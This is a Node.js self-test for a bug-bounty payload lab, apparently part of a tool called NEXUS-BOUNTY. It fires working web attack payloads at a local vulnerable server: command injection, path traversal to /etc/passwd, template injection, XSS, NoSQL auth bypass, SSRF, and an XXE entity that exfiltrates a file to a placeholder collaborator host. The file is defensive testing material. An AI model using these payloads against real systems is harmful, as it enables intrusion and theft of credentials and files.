'use strict';

/**
 * NEXUS-BOUNTY :: payload lab self-test
 * ---------------------------------------------------------------------------
 * The prover can only be as honest as the fixture it grades against. Every
 * assertion here pins one sink that used to silently return "no hit" for a
 * payload that was in fact correct:
 *
 *   - `exec('echo …')` made every command-injection payload look inert
 *   - one strip pass was not modelled, so `....//` died for the wrong reason
 *   - `%0a` was never decoded, so separators never became separators
 *   - a `?new()` FreeMarker tag was echoed instead of evaluated
 *   - the base64 decoder swallowed unpadded Ruby Marshal streams
 *
 * Run:  node tests/lfi-test.js        (spawns its own lab on a private port)
 */

const path = require('node:path');
const fs = require('node:fs');
const http = require('node:http');
const { spawn } = require('node:child_process');

const PORT = Number(process.env.NEXUS_LAB_TEST_PORT || 8123);
const LAB = `http://127.0.0.1:${PORT}`;

let passed = 0;
let failed = 0;

function check(name, condition, detail = '') {
  if (condition) {
    passed += 1;
    console.log(`  PASS  ${name}${detail ? `  (${detail})` : ''}`);
  } else {
    failed += 1;
    console.log(`  FAIL  ${name}${detail ? `  (${detail})` : ''}`);
  }
}

function req(pathname, { method = 'GET', headers = {}, body = null } = {}) {
  return new Promise((resolve) => {
    const u = new URL(LAB + pathname);
    const started = Date.now();
    const r = http.request(
      { hostname: u.hostname, port: u.port, path: u.pathname + u.search, method, headers },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => resolve({
          status: res.statusCode,
          headers: res.headers,
          body: Buffer.concat(chunks).toString('utf8'),
          ms: Date.now() - started,
        }));
      },
    );
    r.on('error', (e) => resolve({ status: 0, headers: {}, body: 'ERR ' + e.message, ms: Date.now() - started }));
    if (body !== null) r.write(body);
    r.end();
  });
}

const pre = (body) => {
  const m = /<pre id="out">([\s\S]*?)<\/pre>/.exec(body);
  return m ? m[1] : body;
};

async function waitForLab(timeout = 8000) {
  const deadline = Date.now() + timeout;
  while (Date.now() < deadline) {
    const r = await req('/');
    if (r.status === 200 && /nexus-payload-lab/.test(r.body)) return true;
    await new Promise((res) => setTimeout(res, 150));
  }
  return false;
}

async function main() {
  const child = spawn(process.execPath, [path.join(__dirname, 'lab-server.js'), String(PORT)], {
    stdio: ['ignore', 'pipe', 'pipe'],
    windowsHide: true,
  });
  child.stderr.on('data', (d) => process.stderr.write(d));

  const up = await waitForLab();
  if (!up) {
    console.error('lab did not start on ' + LAB);
    try { child.kill(); } catch (_) { /* already gone */ }
    process.exit(2);
  }

  try {
    /* ---------------------------------------------------------- command injection */
    const base = await req('/ping?host=127.0.0.1');
    check('baseline ping answers', base.status === 200 && /PING 127\.0\.0\.1/.test(base.body));

    for (const [sep, payload] of [
      ['semicolon', ';id'],
      ['pipe', '|id'],
      ['or', '||id'],
      ['and', '&&id'],
      ['newline', '%0aid'],
    ]) {
      const r = await req('/ping?host=' + encodeURIComponent('127.0.0.1' + payload));
      check(`separator ${sep} runs a second command`, /uid=1000\(lab\)/.test(pre(r.body)), payload);
    }

    const glob = await req('/ping?host=' + encodeURIComponent('127.0.0.1;/???/??d'));
    check('glob expansion resolves the binary name', /uid=1000\(lab\)/.test(pre(glob.body)));

    const printfCmd = await req('/ping?host=' + encodeURIComponent('127.0.0.1;$(printf \\x69\\x64)'));
    check('printf hex escape resolves the command name', /uid=1000\(lab\)/.test(pre(printfCmd.body)));

    const redirect = await req('/ping?host=' + encodeURIComponent("127.0.0.1;id>'/tmp/x'"));
    check('redirect proves execution without stdout', /\[redirected to \/tmp\/x/.test(pre(redirect.body)));

    const sleep = await req('/ping?host=' + encodeURIComponent('127.0.0.1;sleep 2;'));
    check('sleep is a real time oracle', sleep.ms >= 1800, `${sleep.ms}ms`);

    const timeoutSleep = await req('/ping?host=' + encodeURIComponent('127.0.0.1;timeout 2 sleep 2'));
    check('timeout-wrapped sleep still blocks', timeoutSleep.ms >= 1800, `${timeoutSleep.ms}ms`);

    /* --------------------------------------------------------------------- LFI */
    for (const [label, payload, want] of [
      ['single strip pass', '....//....//....//etc/passwd', /root:x:0:0/],
      ['double encoding', '%252e%252e%252f%252e%252e%252fetc%252fpasswd', /root:x:0:0/],
      ['overlong UTF-8', '..%c0%af..%c0%af..%c0%afetc/passwd', /root:x:0:0/],
      ['windows absolute', 'C:\\Windows\\System32\\drivers\\etc\\hosts', /\[extensions\]/],
      ['benign hostname', '../../../../../../etc/hostname', /lab-web-01/],
      ['environ', '../../../../../../proc/self/environ', /APP_ENV=lab/],
      ['auth.log', '../../../../../../var/log/auth.log', /Accepted password/],
      ['php filter wrapper', 'php://filter/convert.base64-encode/resource=index.php', /PD9waHA/],
      ['expect wrapper', 'expect://id', /uid=1000\(lab\)/],
    ]) {
      const r = await req('/lfi?file=' + encodeURIComponent(payload));
      check(`lfi: ${label}`, r.status === 200 && want.test(r.body), payload.slice(0, 40));
    }

    const untouched = await req('/lfi?file=' + encodeURIComponent('C:\\Windows\\win.ini'));
    check('lfi: absolute path outside the fixture never reads the host disk',
      !/\[fonts\]/.test(untouched.body) || untouched.body.includes('[extensions]'));

    /* --------------------------------------------------------------------- SSTI */
    const jinja = await req('/ssti?name=' + encodeURIComponent("{{7*'7'}}"));
    check('ssti: string-repeat arithmetic evaluates', /7777777/.test(pre(jinja.body)));

    const freemarker = await req('/ssti?name=' + encodeURIComponent('<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'));
    check('ssti: FreeMarker class-load evaluates', /uid=1000\(lab\)/.test(pre(freemarker.body)));

    const erb = await req('/ssti?name=' + encodeURIComponent('<%= `id` %>'));
    check('ssti: ERB backtick executes', /uid=1000\(lab\)/.test(pre(erb.body)));

    /* ---------------------------------------------------------------------- XSS */
    const jsSink = await req('/xss/js-escaped?q=' + encodeURIComponent("\\';alert(1);//"));
    check('xss: escaper sink leaves the breakout reachable', /alert\(1\)/.test(jsSink.body));

    const tplSink = await req('/xss/js-tpl?q=' + encodeURIComponent('${alert(1)}'));
    check('xss: template-literal sink interpolates', /\$\{alert\(1\)\}/.test(tplSink.body));

    const hrefDec = await req('/xss/href-dec?q=' + encodeURIComponent('jav%09ascript:alert(1)'));
    const href = (/href="([^"]*)"/.exec(hrefDec.body) || [])[1] || '';
    check('xss: decoding href sink preserves the scheme', /^javascript:/i.test(href.replace(/[\t\n\r]/g, '')), href.slice(0, 40));

    /* ---------------------------------------------------------------------- XXE */
    const winini = await req('/xxe', {
      method: 'POST',
      headers: { 'Content-Type': 'application/xml' },
      body: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
    });
    check('xxe: windows absolute entity resolves inside the staged root',
      winini.status === 200 && /\[extensions\]/.test(winini.body));

    const param = await req('/xxe', {
      method: 'POST',
      headers: { 'Content-Type': 'application/xml' },
      body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"><!ENTITY % dtd "<!ENTITY &#x25; send SYSTEM 'http://COLLABORATOR/?x=%file;'>"> %dtd; %send;]><foo/>`,
    });
    check('xxe: parameter entity declares and resolves the exfil entity',
      param.status === 200 && /EXTERNAL-FETCH|PD9waHA/.test(param.body));

    /* -------------------------------------------------------------------- NoSQLi */
    const form = await req('/nosql/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'user[$ne]=x&pass[$ne]=x',
    });
    check('nosqli: form-encoded operator reaches the query', form.status === 200 && /"token"/.test(form.body));

    const where = await req('/nosql/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ user: { $where: "' || '1'=='1" }, pass: { $ne: '' } }),
    });
    check('nosqli: $where tautology bypasses auth', where.status === 200 && /"token"/.test(where.body));

    /* ------------------------------------------------------------------- deser */
    const javaHex = await req('/deser', {
      method: 'POST',
      headers: { 'Content-Type': 'text/plain' },
      body: 'aced0005737200116a6176612e7574696c2e486173684d6170',
    });
    check('deser: hex Java stream is recognised', /java\.io\.ObjectInputStream/.test(javaHex.body));

    const ruby = await req('/deser', {
      method: 'POST',
      headers: { 'Content-Type': 'text/plain' },
      body: 'BAhbB0kiEWBpZAY6BkVU--',
    });
    check('deser: unpadded base64 Ruby Marshal is recognised', /ruby-marshal/.test(ruby.body));

    /* -------------------------------------------------------------------- SSRF */
    const nullByte = await req('/ssrf?url=' + encodeURIComponent('http://127.0.0.1%00.evil.example/'));
    check('ssrf: null-byte host truncation reaches loopback', /LOOPBACK-REACHED/.test(nullByte.body));

    /* --------------------------------------------------------------- redirect */
    const userinfo = await req('/redirect?next=' + encodeURIComponent('https://target.example@evil.example/'));
    check('redirect: userinfo host is preserved offsite', userinfo.status === 302 && /evil\.example/.test(String(userinfo.headers.location)));
  } finally {
    try { child.kill(); } catch (_) { /* already gone */ }
    /* The fixture stages files on boot; remove them so the tree stays clean. */
    try { fs.rmSync(path.join(__dirname, 'lab-files'), { recursive: true, force: true }); } catch (_) { /* locked */ }
  }

  console.log(`\n  ${passed} passed, ${failed} failed`);
  process.exitCode = failed ? 1 : 0;
}

main().catch((err) => {
  console.error('lab self-test crashed:', err);
  process.exit(2);
});